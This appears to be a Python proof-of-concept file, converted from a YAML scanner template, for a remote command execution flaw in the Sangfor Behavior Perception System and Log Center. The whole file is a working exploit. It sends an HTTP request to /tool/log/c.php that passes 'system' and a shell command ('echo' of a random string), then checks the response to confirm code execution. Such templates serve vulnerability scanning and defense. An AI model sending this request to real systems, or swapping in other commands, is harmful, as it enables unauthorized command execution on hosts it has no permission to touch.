# -*- coding: utf-8 -*-
# POC: Sangfor Behavior Perception System && Log Center Remote Command Execution Vulnerability  [severity: high]
# 源文件: 47 - T12.yml  (由 poc2py.py 从 YAML 精确转换, 1:1 镜像)
# Python 脚本 POC: vuln5.py 加载器 exec 后提取模块级 POC 字典, 语义与 YAML 完全一致
# 5 要素: info(名称/等级) / http[].method|path(目标) / payloads(载荷) /
#          http[].matchers(状态码/返回信息) / extractors(指纹提取)
POC = {'id': 'Sangfor-Behavior-Perception-System-Log-Center-Remote-Command-Execution-Vulnerability',
 'info': {'name': 'Sangfor Behavior Perception System && Log Center Remote Command Execution '
                  'Vulnerability',
          'author': 'hacktifycs',
          'severity': 'high',
          'description': 'An adversary can perform a Remote Code Execution',
          'reference': 'unknown',
          'tags': 'sangfor, rce'},
 'requests': [{'raw': ['GET /tool/log/c.php?strip_slashes=system&host=echo%20{{randstr}} HTTP/1.1\n'
                       'Host: {{Hostname}}\n'
                       'Cache-Control: max-age=0\n'
                       'Accept: '
                       'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9\n'
                       'Accept-Language: en-US,en;q=0.9\n'
                       'Connection: close\n'
                       '\n'],
               'matchers-condition': 'and',
               'matchers': [{'type': 'word', 'words': ['{{randstr}}'], 'part': 'body'},
                            {'type': 'status', 'status': [200]}]}]}
